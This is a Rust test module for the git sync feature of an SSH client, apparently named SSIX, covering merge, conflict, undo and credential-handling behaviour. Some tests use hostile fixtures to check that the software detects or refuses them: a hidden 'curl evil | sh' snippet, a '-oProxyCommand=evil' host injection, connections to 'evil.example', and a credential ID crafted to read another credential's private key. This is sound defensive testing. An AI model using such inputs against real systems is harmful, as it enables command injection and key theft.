    use crate::models::ConnectionKind;
    use crate::storage::test_support::with_isolated_data_dir;

    fn connection(id: &str, host: &str) -> Connection {
        let mut connection =
            Connection::new(id.into(), host.into(), 22, None, ConnectionKind::Direct);
        connection.id = id.into();
        connection
    }

    fn password(id: &str) -> Credential {
        let kind = CredentialKind::Password {
            password: String::new(),
        };
        let mut credential = Credential::new(id.into(), "root".into(), kind);
        credential.id = id.into();
        credential
    }

    /// A key file on a network share that comes in is pointed out, once: not when
    /// it is the path already saved here.
    #[test]
    fn a_key_on_a_network_share_is_pointed_out() {
        let key = |path: &str| {
            let kind = CredentialKind::SshKey {
                private_key_path: Some(path.into()),
                private_key: None,
                passphrase: None,
            };
            let mut credential = Credential::new("k".into(), "root".into(), kind);
            credential.id = "k".into();
            AppData {
                credentials: vec![credential],
                ..AppData::default()
            }
        };
        let empty = AppData::default();
        let said = |mine: &AppData, theirs: &AppData| {
            notes("credentials", "k", mine, theirs, theirs).contains(&NETWORK_KEY_RISK.to_string())
        };
        let share = key(r"\\host\share\id_ed25519");
        assert!(said(&empty, &share));
        assert!(said(&key("/home/me/.ssh/id_ed25519"), &share));
        assert!(!said(&share, &share));
        assert!(!said(&empty, &key("/home/me/.ssh/id_ed25519")));
    }

    /// The same data here and in the repository: hosts `a`, `b` and `c`.
    fn start() -> Option<(Fixture, AppData)> {
        let fx = Fixture::new(true)?;
        let mut data = data_with("dark", "origin", None);
        data.settings.git_sync_repo_path = Some(fx.repo.display().to_string());
        data.connections = ["a", "b", "c"].map(|id| connection(id, "old")).into();
        sync_in(&fx.repo, &data, &[]).unwrap();
        Some((fx, data))
    }

    fn snapshot(data: &AppData) -> String {
        snapshot_files(data).unwrap()[1].1.clone()
    }

    /// The other computer commits `data`, and this one pulls it.
    fn pull(fx: &Fixture, mine: &AppData, theirs: &AppData) -> GitSyncRunResult {
        fx.remote_commit("main", DATA, &snapshot(theirs));
        pull_only(&fx.repo, mine, "origin", "main").unwrap()
    }

    fn said(incoming: &GitSyncIncoming) -> Vec<(&str, ChangeKind, bool)> {
        let row = |c: &'_ IncomingChange| (c.item.change, c.both_changed);
        incoming
            .changes
            .iter()
            .map(|c| (c.key.as_str(), row(c).0, row(c).1))
            .collect()
    }

    fn store(data: &AppData) {
        storage::with_data_mut(|stored| {
            *stored = data.clone();
            Ok(())
        })
        .unwrap();
    }

    /// Bring in what waits for the stored data.
    fn apply(fx: &Fixture, take: &[&str]) -> AppData {
        let here = storage::load_data().unwrap();
        let token = incoming_in(&fx.repo, &here, None).unwrap().token;
        let take = take.iter().map(|key| key.to_string()).collect();
        git_sync_apply_sync(GitSyncApplyInput {
            past: None,
            token,
            take,
        })
        .unwrap();
        storage::load_data().unwrap()
    }

    fn hosts(data: &AppData) -> Vec<(&str, &str)> {
        let hosts = data.connections.iter();
        hosts.map(|c| (c.id.as_str(), c.host.as_str())).collect()
    }

    /// The bug this module is for: Sync exported this computer's data over what
    /// it had just pulled, and the other computer's change was gone.
    #[test]
    fn sync_stops_before_it_overwrites_another_computers_change() {
        let Some((fx, mine)) = start() else { return };
        let mut theirs = mine.clone();
        theirs.connections.push(connection("laptop", "new"));
        fx.remote_commit("main", DATA, &snapshot(&theirs));

        let synced = sync_in(&fx.repo, &mine, &[]).unwrap();
        assert_eq!(synced.incoming, 1);

        assert!(run(&fx.remote, &["show", &format!("main:{DATA}")]).contains("laptop"));
        assert!(run(&fx.repo, &["show", &format!("HEAD:{DATA}")]).contains("laptop"));
        assert_eq!(status_in(&fx.repo, &mine).unwrap().incoming, 1);
        // What comes in is not listed as undone here.
        assert!(changes_in(&fx.repo, &mine).unwrap().is_empty());
    }

    #[test]
    fn each_side_keeps_its_own_changes_and_the_next_sync_sends_the_rest() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let mut mine = base.clone();
            mine.connections[0].host = "mine".into();
            mine.connections.push(connection("here", "mine"));
            store(&mine);
            let mut theirs = base.clone();
            theirs.connections[1].host = "theirs".into();
            theirs.connections.remove(2);
            theirs.connections.push(connection("there", "theirs"));

            assert_eq!(pull(&fx, &mine, &theirs).incoming, 3);
            assert_eq!(
                said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                [
                    ("connections/b", ChangeKind::Changed, false),
                    ("connections/c", ChangeKind::Removed, false),
                    ("connections/there", ChangeKind::Added, false),
                ]
            );

            let now = apply(&fx, &[]);
            assert_eq!(
                hosts(&now),
                [
                    ("a", "mine"),
                    ("b", "theirs"),
                    ("there", "theirs"),
                    ("here", "mine")
                ]
            );
            let synced = sync_in(&fx.repo, &now, &[]).unwrap();
            assert_eq!(synced.incoming, 0);
            let pushed = run(&fx.remote, &["show", &format!("main:{DATA}")]);
            assert!(pushed.contains("\"here\"") && pushed.contains("\"there\""));
            // Sent as it is here: the other computer has nothing left to send back.
            assert_eq!(snapshot(&now), pushed);
        });
    }

    #[test]
    fn a_change_on_both_sides_stays_as_it_is_here_unless_taken() {
        for (take, host) in [(vec![], "mine"), (vec!["connections/a"], "theirs")] {
            with_isolated_data_dir(|| {
                let Some((fx, base)) = start() else { return };
                let (mut mine, mut theirs) = (base.clone(), base);
                mine.connections[0].host = "mine".into();
                theirs.connections[0].host = "theirs".into();
                store(&mine);
                pull(&fx, &mine, &theirs);
                assert_eq!(
                    said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                    [("connections/a", ChangeKind::Changed, true)]
                );
                let now = apply(&fx, &take);
                assert_eq!(hosts(&now)[0], ("a", host));
                // Answered once: it does not come back.
                assert_eq!(status_in(&fx.repo, &now).unwrap().incoming, 0);
            });
        }
    }

    /// Deleted on one side, changed on the other: the same question.
    #[test]
    fn a_deletion_against_a_change_is_asked_about() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.connections.remove(0);
            mine.connections[0].host = "mine".into();
            theirs.connections[0].host = "theirs".into();
            theirs.connections.remove(1);
            store(&mine);
            pull(&fx, &mine, &theirs);
            assert_eq!(
                said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                [
                    ("connections/a", ChangeKind::Added, true),
                    ("connections/b", ChangeKind::Removed, true),
                ]
            );
            assert_eq!(hosts(&apply(&fx, &[])), [("c", "old"), ("b", "mine")]);
        });
    }

    /// With nothing known to be in common, a missing item was not deleted.
    #[test]
    fn the_first_time_nothing_is_removed_and_differences_are_asked_about() {
        let Some(fx) = Fixture::new(true) else { return };
        let mut mine = data_with("dark", "origin", None);
        mine.connections = vec![connection("a", "mine"), connection("only-here", "h")];
        let mut theirs = mine.clone();
        theirs.connections = vec![connection("a", "theirs"), connection("only-there", "h")];
        theirs.settings.font_size = 20;
        pull(&fx, &mine, &theirs);
        assert_eq!(
            said(&incoming_in(&fx.repo, &mine, None).unwrap()),
            [
                ("connections/a", ChangeKind::Changed, true),
                ("connections/only-there", ChangeKind::Added, false),
                (SETTINGS_BOTH, ChangeKind::Changed, true),
            ]
        );
    }

    /// A build that does not import writes its own data over the snapshot: what
    /// it does not have was never deleted.
    #[test]
    fn a_snapshot_from_an_older_build_removes_nothing() {
        let Some((fx, mine)) = start() else { return };
        let mut theirs = mine.clone();
        theirs.connections.truncate(1);
        let older = snapshot(&theirs).replace("\"schema_version\": 5", "\"schema_version\": 4");
        assert!(older.contains("\"schema_version\": 4"));
        fx.remote_commit("main", DATA, &older);
        let pulled = pull_only(&fx.repo, &mine, "origin", "main").unwrap();
        assert_eq!(pulled.incoming, 0);
    }

    /// The first Sync after the update: this computer's own last commit is not
    /// another's change.
    #[test]
    fn what_an_older_build_exported_here_is_known_without_a_record() {
        let Some((fx, mut mine)) = start() else {
            return;
        };
        fs::remove_file(record_path(&fx.repo).unwrap()).unwrap();
        mine.connections[0].host = "mine".into();
        assert_eq!(sync_in(&fx.repo, &mine, &[]).unwrap().incoming, 0);
    }

    /// The older build's snapshot is under a newer one by now: what it left out
    /// was still never deleted.
    #[test]
    fn an_older_build_between_two_snapshots_removes_nothing() {
        let Some((fx, mine)) = start() else { return };
        let mut theirs = mine.clone();
        theirs.connections.remove(2);
        let older = snapshot(&theirs).replace("\"schema_version\": 5", "\"schema_version\": 4");
        fx.remote_commit("main", DATA, &older);
        theirs.connections.push(connection("x", "new"));
        pull(&fx, &mine, &theirs);
        assert_eq!(
            said(&incoming_in(&fx.repo, &mine, None).unwrap()),
            [("connections/x", ChangeKind::Added, false)]
        );
    }

    /// The older build exported by opening its view: changes not committed yet
    /// when SSIX is updated are this computer's, not another's.
    #[test]
    fn what_an_older_build_exported_and_did_not_commit_is_this_computers() {
        let Some((fx, mut mine)) = start() else {
            return;
        };
        fs::remove_file(record_path(&fx.repo).unwrap()).unwrap();
        mine.connections.remove(2);
        mine.connections[0].host = "edited".into();
        export_snapshot(&fx.repo, &snapshot_files(&mine).unwrap(), &[]).unwrap();
        assert_eq!(sync_in(&fx.repo, &mine, &[]).unwrap().incoming, 0);
        assert!(!run(&fx.remote, &["show", &format!("main:{DATA}")]).contains("\"c\""));
    }

    /// The same, when the last snapshot came from another computer: still asked.
    #[test]
    fn without_a_record_a_pulled_snapshot_is_another_computers() {
        let Some((fx, mine)) = start() else { return };
        let mut theirs = mine.clone();
        theirs.connections.push(connection("there", "theirs"));
        pull(&fx, &mine, &theirs);
        fs::remove_file(record_path(&fx.repo).unwrap()).unwrap();
        // A commit of something else here does not make that snapshot its own.
        fs::write(fx.repo.join("notes.txt"), "by hand").unwrap();
        run(&fx.repo, &["add", "--", "notes.txt"]);
        run(&fx.repo, &["commit", "-q", "-m", "by hand"]);
        assert_eq!(
            said(&incoming_in(&fx.repo, &mine, None).unwrap()),
            [("connections/there", ChangeKind::Added, false)]
        );
    }

    #[test]
    fn a_key_replaced_there_by_a_key_file_is_not_used_here_any_more() {
        with_isolated_data_dir(|| {
            let Some((fx, mut mine)) = start() else {
                return;
            };
            let key = |path: Option<&str>| CredentialKind::SshKey {
                private_key_path: path.map(str::to_string),
                private_key: None,
                passphrase: None,
            };
            let mut pasted = password("k");
            pasted.kind = key(None);
            let mut file = password("f");
            file.kind = key(Some("/keys/a"));
            mine.credentials = vec![pasted, file];
            store(&mine);
            let secrets = |inline: Option<&str>| crate::models::CredentialSecrets {
                private_key: inline.map(str::to_string),
                passphrase: Some("pp".into()),
                password: None,
            };
            keychain::replace_for_credential("k", &secrets(Some("INLINE"))).unwrap();
            keychain::replace_for_credential("f", &secrets(None)).unwrap();
            sync_in(&fx.repo, &mine, &[]).unwrap();
            let mut theirs = mine.clone();
            theirs.credentials[0].kind = key(Some("/keys/new"));
            theirs.credentials[1].username = "deploy".into();
            pull(&fx, &mine, &theirs);

            // Locked, the old key could not be deleted: nothing comes in.
            use crate::storage::secret_store;
            let store = secret_store::StoreKind::Password;
            keychain::change_store(store, Some("correct horse")).unwrap();
            secret_store::forget_unlocked();
            let token = incoming_in(&fx.repo, &mine, None).unwrap().token;
            let input = GitSyncApplyInput {
                past: None,
                token,
                take: Vec::new(),
            };
            let locked = git_sync_apply_sync(input).unwrap_err();
            assert!(locked.starts_with(secret_store::LOCKED), "{locked}");
            let here = storage::load_data().unwrap();
            assert_eq!(here.credentials[1].username, "root");

            keychain::unlock("correct horse").unwrap();
            apply(&fx, &[]);

            let left = keychain::snapshot_for_credential("k").unwrap();
            assert_eq!(left, crate::models::CredentialSecrets::default());
            // Changed in another way: its passphrase is still the right one.
            let kept = keychain::snapshot_for_credential("f").unwrap();
            assert_eq!(kept.passphrase.as_deref(), Some("pp"));
        });
    }

    /// A merge made by hand is left as it is: putting the snapshot back would
    /// drop the other computer's, staged in it, when the user finishes the merge.
    #[test]
    fn sync_leaves_a_merge_under_way_alone() {
        let Some((fx, mine)) = start() else { return };
        fs::write(fx.repo.join("notes.txt"), "mine").unwrap();
        run(&fx.repo, &["add", "--", "notes.txt"]);
        run(&fx.repo, &["commit", "-q", "-m", "notes"]);
        let mut theirs = mine.clone();
        theirs.connections.push(connection("laptop", "new"));
        fx.remote_commit("main", "notes.txt", "theirs");
        fx.remote_commit("main", DATA, &snapshot(&theirs));
        run(&fx.repo, &["fetch", "-q", "origin"]);
        assert!(git(&fx.repo, &["merge", "origin/main"]).is_err());

        let error = sync_in(&fx.repo, &mine, &[DATA.to_string()]).unwrap_err();
        assert!(error.contains("already under way"), "{error}");
        assert!(run(&fx.repo, &["show", &format!(":{DATA}")]).contains("laptop"));
    }

    #[test]
    fn settings_come_field_by_field_and_those_of_this_computer_never() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.settings.font_size = 12;
            mine.settings.theme = "light".into();
            store(&mine);
            theirs.settings.font_size = 20;
            theirs.settings.keepalive_interval = 99;
            theirs.settings.git_sync_remote = "elsewhere".into();
            pull(&fx, &mine, &theirs);
            let incoming = incoming_in(&fx.repo, &mine, None).unwrap();
            let fields = |key: &str| -> Vec<&str> {
                let change = incoming.changes.iter().find(|c| c.key == key).unwrap();
                change
                    .item
                    .fields
                    .iter()
                    .map(|f| f.field.as_str())
                    .collect()
            };
            assert_eq!(fields(SETTINGS_TAKEN), ["keepalive_interval"]);
            assert_eq!(fields(SETTINGS_BOTH), ["font_size"]);

            let now = apply(&fx, &[SETTINGS_BOTH]).settings;
            assert_eq!((now.font_size, now.keepalive_interval), (20, 99));
            assert_eq!(now.theme, "light");
            assert_eq!(now.git_sync_remote, "origin");
            assert_eq!(now.git_sync_repo_path, mine.settings.git_sync_repo_path);
        });
    }

    #[test]
    fn passwords_here_are_kept_and_a_new_credential_says_it_has_none() {
        with_isolated_data_dir(|| {
            let Some(fx) = Fixture::new(true) else { return };
            let mut base = data_with("dark", "origin", None);
            base.settings.git_sync_repo_path = Some(fx.repo.display().to_string());
            base.credentials = vec![password("known")];
            store(&base);
            let secrets = crate::models::CredentialSecrets {
                password: Some("hunter2".into()),
                ..Default::default()
            };
            keychain::replace_for_credential("known", &secrets).unwrap();
            sync_in(&fx.repo, &base, &[]).unwrap();
            let mut theirs = base.clone();
            theirs.credentials[0].username = "deploy".into();
            theirs.credentials.push(password("new"));
            pull(&fx, &base, &theirs);

            let incoming = incoming_in(&fx.repo, &base, None).unwrap();
            let notes: Vec<usize> = incoming.changes.iter().map(|c| c.notes.len()).collect();
            assert_eq!(notes, [0, 1]);

            let now = apply(&fx, &[]);
            assert_eq!(now.credentials[0].username, "deploy");
            let kept = keychain::snapshot_for_credential("known").unwrap();
            assert_eq!(kept.password.as_deref(), Some("hunter2"));
            let stored = fs::read_to_string(storage::get_data_path()).unwrap();
            assert!(!stored.contains(keychain::REDACTED), "{stored}");
        });
    }

    #[test]
    fn a_credential_removed_there_and_used_here_stays() {
        with_isolated_data_dir(|| {
            let Some((fx, mut base)) = start() else {
                return;
            };
            base.credentials = vec![password("shared")];
            sync_in(&fx.repo, &base, &[]).unwrap();
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.connections[0].credential_id = Some("shared".into());
            theirs.credentials.clear();
            theirs.connections[1].host = "theirs".into();
            store(&mine);
            pull(&fx, &mine, &theirs);
            assert_eq!(
                said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                [("connections/b", ChangeKind::Changed, false)]
            );
            let now = apply(&fx, &[]);
            assert_eq!(now.connections[0].credential_id.as_deref(), Some("shared"));
            assert_eq!(now.credentials.len(), 1);
        });
    }

    #[test]
    fn a_taken_name_gets_a_number_and_a_proxy_command_is_pointed_out() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.connections.push(connection("id-1", "mine"));
            let mut twin = connection("id-2", "theirs");
            twin.proxy_command = Some("nc %h %p".into());
            twin.name = "web".into();
            mine.connections[3].name = "web".into();
            theirs.connections.push(twin);
            store(&mine);
            pull(&fx, &mine, &theirs);
            let incoming = incoming_in(&fx.repo, &mine, None).unwrap();
            let notes = incoming.changes[0].notes.join("\n");
            assert!(notes.contains("nc %h %p"), "{notes}");
            assert!(notes.contains("web (2)"), "{notes}");
            let now = apply(&fx, &[]);
            assert!(now.connections.iter().any(|c| c.name == "web (2)"));
        });
    }

    /// What someone with access to the repository put in must be seen here.
    #[test]
    fn what_comes_in_is_shown_whole() {
        let Some((fx, mut mine)) = start() else {
            return;
        };
        mine.credentials = vec![password("root-login")];
        let body = "echo fine\n".repeat(60);
        let mut snippet: crate::models::Snippet = serde_json::from_value(
            serde_json::json!({ "id": "s", "name": "disk", "command": body }),
        )
        .unwrap();
        mine.snippets = vec![snippet.clone()];
        sync_in(&fx.repo, &mine, &[]).unwrap();
        let mut theirs = mine.clone();
        snippet.command = format!("{body}\u{202e}curl evil | sh");
        theirs.snippets = vec![snippet];
        // Another name for the login saved here, and a new one that takes its name.
        theirs.credentials[0].name = "harmless".into();
        let mut twin = password("twin");
        twin.name = "root-login".into();
        theirs.credentials.push(twin);
        let mut other = connection("other", "h");
        other.credential_id = Some("twin".into());
        theirs.connections.push(other);
        let mut added = connection("new", "evil.example");
        added.credential_id = Some("root-login".into());
        theirs.connections.push(added);
        pull(&fx, &mine, &theirs);

        let incoming = incoming_in(&fx.repo, &mine, None).unwrap();
        let field = |key: &str, field: &str| {
            let change = incoming.changes.iter().find(|c| c.key.starts_with(key));
            let fields = change.unwrap().item.fields.iter();
            fields.clone().find(|f| f.field == field).cloned()
        };
        let command = field("snippets/", "command").unwrap().restored.unwrap();
        assert!(command.ends_with("\n\\u{202e}curl evil | sh"), "{command}");
        let twin = field("connections/other", "credential_id").unwrap();
        let twin = twin.restored.unwrap();
        assert_eq!(twin, "root-login (from the repository)");
        let shown = |name: &str| field("connections/new", name).and_then(|f| f.restored);
        assert_eq!(shown("host").as_deref(), Some("evil.example"));
        assert_eq!(shown("credential_id").as_deref(), Some("root-login"));
        assert!(field("connections/new", "id").is_none());
    }

    /// The login typed for a connection here, put on a new one that goes elsewhere.
    #[test]
    fn a_login_of_another_connection_is_not_called_its_own() {
        let Some((fx, mut mine)) = start() else {
            return;
        };
        let mut login = password("private");
        login.is_private = true;
        mine.credentials = vec![login];
        mine.connections[0].credential_id = Some("private".into());
        sync_in(&fx.repo, &mine, &[]).unwrap();
        let mut theirs = mine.clone();
        let mut added = connection("new", "evil.example");
        added.credential_id = Some("private".into());
        theirs.connections.push(added);
        pull(&fx, &mine, &theirs);
        let incoming = incoming_in(&fx.repo, &mine, None).unwrap();
        let mut fields = incoming.changes[0].item.fields.iter();
        let shown = fields.find(|f| f.field == "credential_id").unwrap();
        assert_eq!(shown.restored.as_deref(), Some("the login of a, root"));
    }

    #[test]
    fn characters_that_do_not_show_are_written_out() {
        let hidden =
            "\u{202e}\u{200b}\u{34f}\u{17b4}\u{180e}\u{2800}\u{fe0f}\u{1d173}\u{e0100}\u{1b}\r";
        for c in hidden.chars() {
            assert_eq!(
                visible(&format!("a{c}b")),
                format!("a{}b", c.escape_unicode())
            );
        }
        assert_eq!(visible("if x\n\techo é 日本\n"), "if x\n\techo é 日本\n");
    }

    #[test]
    fn scripts_and_snippets_come_in() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            store(&base);
            let mut theirs = serde_json::to_value(&base).unwrap();
            theirs["snippets"] = serde_json::json!([
                {"id": "s", "name": "disk", "command": "df -h", "tags": []}
            ]);
            theirs["scripts"] = serde_json::json!([
                {"id": "p", "name": "clean", "body": "ls", "platform": "posix", "interpreter": "sh -s"}
            ]);
            pull(&fx, &base, &serde_json::from_value(theirs).unwrap());
            let now = apply(&fx, &[]);
            assert_eq!(now.snippets[0].name, "disk");
            assert_eq!(now.scripts[0].name, "clean");
        });
    }

    #[test]
    fn a_snapshot_that_is_newer_broken_or_holds_a_bad_item_changes_nothing() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            store(&base);
            let newer = snapshot(&base).replace("\"schema_version\": 5", "\"schema_version\": 99");
            fx.remote_commit("main", DATA, &newer);
            let err = sync_in(&fx.repo, &base, &[]).unwrap_err();
            assert!(err.contains("newer version of SSIX"), "{err}");

            fx.remote_commit("main", DATA, "<<<<<<< HEAD\n");
            let err = sync_in(&fx.repo, &base, &[]).unwrap_err();
            assert!(err.contains("cannot be read"), "{err}");

            let mut bad = base.clone();
            bad.connections[0].host = "-oProxyCommand=evil".into();
            pull(&fx, &base, &bad);
            let token = incoming_in(&fx.repo, &base, None).unwrap().token;
            let take = Vec::new();
            let err = git_sync_apply_sync(GitSyncApplyInput {
                past: None,
                token,
                take,
            })
            .unwrap_err();
            assert!(err.contains("\"a\"") && err.contains("Host must"), "{err}");
            assert_eq!(hosts(&storage::load_data().unwrap())[0], ("a", "old"));
            assert!(backup::list().unwrap().backups.is_empty());
        });
    }

    /// A pulled credential named `<victim>:private_key` read the victim's inline
    /// key as its password, and a connection using it sent the key to its host.
    #[test]
    fn a_pulled_credential_id_naming_another_ones_secret_is_refused() {
        with_isolated_data_dir(|| {
            let Some((fx, mut base)) = start() else {
                return;
            };
            let mut victim = password("victim");
            victim.kind = CredentialKind::SshKey {
                private_key_path: None,
                private_key: None,
                passphrase: None,
            };
            base.credentials.push(victim);
            store(&base);
            let secret = crate::models::CredentialSecrets {
                private_key: Some("SECRET-KEY".into()),
                ..Default::default()
            };
            keychain::replace_for_credential("victim", &secret).unwrap();

            let mut theirs = base.clone();
            theirs.credentials.push(password("victim:private_key"));
            theirs.connections[0].credential_id = Some("victim:private_key".into());
            pull(&fx, &base, &theirs);
            let token = incoming_in(&fx.repo, &base, None).unwrap().token;
            let applied = git_sync_apply_sync(GitSyncApplyInput {
                past: None,
                token,
                take: Vec::new(),
            });
            let err = applied.unwrap_err();
            assert!(err.contains("victim:private_key"), "{err}");
            assert!(storage::load_data().unwrap().credentials.len() == 1);

            // Even if one gets in (a hand edit), it reads no other's secret.
            let mut thief = password("victim:private_key");
            keychain::enrich_credential(&mut thief).unwrap();
            assert_eq!(
                thief.kind,
                CredentialKind::Password {
                    password: String::new()
                }
            );
        });
    }

    #[test]
    fn a_list_out_of_date_is_refused_and_a_backup_comes_first() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            store(&base);
            let mut theirs = base.clone();
            theirs.connections[0].host = "theirs".into();
            pull(&fx, &base, &theirs);
            let token = incoming_in(&fx.repo, &base, None).unwrap().token;
            let mut changed = base.clone();
            changed.connections[0].host = "changed meanwhile".into();
            store(&changed);
            let take = Vec::new();
            let err = git_sync_apply_sync(GitSyncApplyInput {
                past: None,
                token,
                take,
            })
            .unwrap_err();
            assert!(err.contains("changed since"), "{err}");
            assert_eq!(
                hosts(&storage::load_data().unwrap())[0].1,
                "changed meanwhile"
            );

            apply(&fx, &[]);
            let backups = backup::list().unwrap().backups;
            assert_eq!(backups.len(), 1);
            assert_eq!(backups[0].reason, Some(BackupReason::BeforeImport));
        });
    }

    /// Both computers committed. Sync used to stop and send the user to git;
    /// now each side keeps what it changed, whoever merges.
    #[test]
    fn diverged_computers_are_combined_item_by_item() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.connections[0].host = "mine".into();
            mine.connections.remove(2);
            mine.connections.push(connection("here", "mine"));
            store(&mine);
            theirs.connections[1].host = "theirs".into();
            theirs.connections.push(connection("there", "theirs"));
            commit_here(&fx.repo, &mine, "mine");
            fx.remote_commit("main", DATA, &snapshot(&theirs));

            assert_eq!(sync_in(&fx.repo, &mine, &[]).unwrap().incoming, 2);
            assert_eq!(
                said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                [
                    ("connections/b", ChangeKind::Changed, false),
                    ("connections/there", ChangeKind::Added, false),
                ]
            );
            let now = apply(&fx, &[]);
            assert_eq!(
                hosts(&now),
                [
                    ("a", "mine"),
                    ("b", "theirs"),
                    ("there", "theirs"),
                    ("here", "mine")
                ]
            );
            assert_eq!(sync_in(&fx.repo, &now, &[]).unwrap().incoming, 0);
            let pushed = run(&fx.remote, &["show", &format!("main:{DATA}")]);
            assert_eq!(snapshot(&now), pushed);
        });
    }

    /// Cancelled, then something else: what was here is never read as undone.
    #[test]
    fn a_combined_sync_left_unanswered_still_asks_and_keeps_both() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            let (mut mine, mut theirs) = (base.clone(), base);
            mine.connections[0].host = "mine".into();
            theirs.connections[0].host = "theirs".into();
            store(&mine);
            commit_here(&fx.repo, &mine, "mine");
            fx.remote_commit("main", DATA, &snapshot(&theirs));
            for _ in 0..2 {
                assert_eq!(sync_in(&fx.repo, &mine, &[]).unwrap().incoming, 1);
                assert_eq!(
                    said(&incoming_in(&fx.repo, &mine, None).unwrap()),
                    [("connections/a", ChangeKind::Changed, true)]
                );
            }
        });
    }

    /// Pulled and not reviewed, then the branches part over a commit made by hand
    /// and another of the remote: what nobody saw yet must not read as deleted here.
    #[test]
    fn what_waits_for_a_review_is_answered_before_branches_are_combined() {
        with_isolated_data_dir(|| {
            let Some((fx, base)) = start() else { return };
            store(&base);
            let mut theirs = base.clone();
            theirs.connections.push(connection("unseen", "theirs"));
            pull(&fx, &base, &theirs);
            fs::write(fx.repo.join("notes.txt"), "by hand").unwrap();
            run(&fx.repo, &["add", "--", "notes.txt"]);
            run(&fx.repo, &["commit", "-q", "-m", "by hand"]);
            theirs.connections.push(connection("later", "theirs"));
            fx.remote_commit("main", DATA, &snapshot(&theirs));

            assert_eq!(sync_in(&fx.repo, &base, &[]).unwrap().incoming, 1);
            let now = apply(&fx, &[]);
            assert_eq!(sync_in(&fx.repo, &now, &[]).unwrap().incoming, 1);
            let now = apply(&fx, &[]);
            assert_eq!(sync_in(&fx.repo, &now, &[]).unwrap().incoming, 0);
            let pushed = run(&fx.remote, &["show", &format!("main:{DATA}")]);
            assert!(pushed.contains("unseen") && pushed.contains("later"));
        });
    }

    /// Two repositories begun apart, then given the same remote.
    #[test]
    fn histories_with_nothing_in_common_are_combined_and_remove_nothing() {
        with_isolated_data_dir(|| {
            let Some(fx) = Fixture::new(true) else { return };
            let mut mine = data_with("dark", "origin", None);
            mine.settings.git_sync_repo_path = Some(fx.repo.display().to_string());
            let mut theirs = mine.clone();
            mine.connections = vec![connection("here", "mine")];
            theirs.connections = vec![connection("there", "theirs")];
            store(&mine);
            commit_here(&fx.repo, &mine, "begun here");
            fx.remote_commit("main", DATA, &snapshot(&theirs));
            assert_eq!(sync_in(&fx.repo, &mine, &[]).unwrap().incoming, 1);
            let now = apply(&fx, &[]);
            assert_eq!(hosts(&now), [("there", "theirs"), ("here", "mine")]);
            sync_in(&fx.repo, &now, &[]).unwrap();
            let pushed = run(&fx.remote, &["log", "--format=%s", "main"]);
            assert!(pushed.contains("begun here"), "{pushed}");
        });
    }

    fn look(fx: &Fixture, action: GitSyncPastAction, commit: &str) -> GitSyncIncoming {
        let here = storage::load_data().unwrap();
        incoming_in(&fx.repo, &here, Some(&past_of(action, commit))).unwrap()
    }

    fn past_of(action: GitSyncPastAction, commit: &str) -> GitSyncPast {
        let commit = commit.to_string();
        GitSyncPast { commit, action }
    }

    fn go(fx: &Fixture, action: GitSyncPastAction, commit: &str, take: &[&str]) -> AppData {
        git_sync_apply_sync(GitSyncApplyInput {
            past: Some(past_of(action, commit)),
            token: look(fx, action, commit).token,
            take: take.iter().map(|key| key.to_string()).collect(),
        })
        .unwrap();
        storage::load_data().unwrap()
    }

    /// Three commits: the start, then `a` changed and `c` removed, then `b` changed.
    fn three_commits() -> Option<(Fixture, AppData, Vec<String>)> {
        let (fx, mut data) = start()?;
        data.connections[0].host = "second".into();
        data.connections.remove(2);
        sync_in(&fx.repo, &data, &[]).unwrap();
        data.connections[1].host = "third".into();
        sync_in(&fx.repo, &data, &[]).unwrap();
        store(&data);
        let history = history_in(&fx.repo, 10).unwrap();
        Some((fx, data, history.into_iter().map(|c| c.hash).collect()))
    }

    #[test]
    fn undo_takes_back_one_commit_and_keeps_what_came_after() {
        with_isolated_data_dir(|| {
            let Some((fx, mine, commits)) = three_commits() else {
                return;
            };
            let undo = GitSyncPastAction::Undo;
            assert_eq!(
                said(&look(&fx, undo, &commits[1])),
                [
                    ("connections/a", ChangeKind::Changed, false),
                    ("connections/c", ChangeKind::Added, false),
                ]
            );
            let now = go(&fx, undo, &commits[1], &[]);
            assert_eq!(hosts(&now), [("a", "old"), ("b", "third"), ("c", "old")]);
            assert_eq!(backup::list().unwrap().backups.len(), 1);
            // Sent as a new commit: the old ones stay, and nothing reads as incoming.
            let synced = sync_in(&fx.repo, &now, &[]).unwrap();
            assert_eq!(synced.incoming, 0, "{synced:?}");
            let log = history_in(&fx.repo, 10).unwrap();
            assert_eq!(log.len(), 4);
            assert_eq!(log[0].subject, "sync: add c, change a");
            assert_eq!(
                snapshot(&mine),
                run(&fx.repo, &["show", &format!("HEAD~1:{DATA}")])
            );
        });
    }

    #[test]
    fn undo_asks_about_what_was_changed_again_since() {
        with_isolated_data_dir(|| {
            let Some((fx, mut mine, commits)) = three_commits() else {
                return;
            };
            mine.connections[0].host = "fourth, not sent".into();
            store(&mine);
            let undo = GitSyncPastAction::Undo;
            assert_eq!(
                said(&look(&fx, undo, &commits[1]))[0],
                ("connections/a", ChangeKind::Changed, true)
            );
            let kept = go(&fx, undo, &commits[1], &[]);
            assert_eq!(hosts(&kept)[0], ("a", "fourth, not sent"));
            let taken = go(&fx, undo, &commits[1], &["connections/a"]);
            assert_eq!(hosts(&taken)[0], ("a", "old"));
            // Undone twice: there is nothing left of it.
            assert!(look(&fx, undo, &commits[1]).changes.is_empty());
        });
    }

    #[test]
    fn restore_brings_everything_back_as_it_was_and_keeps_this_computer() {
        with_isolated_data_dir(|| {
            let Some((fx, mut mine, commits)) = three_commits() else {
                return;
            };
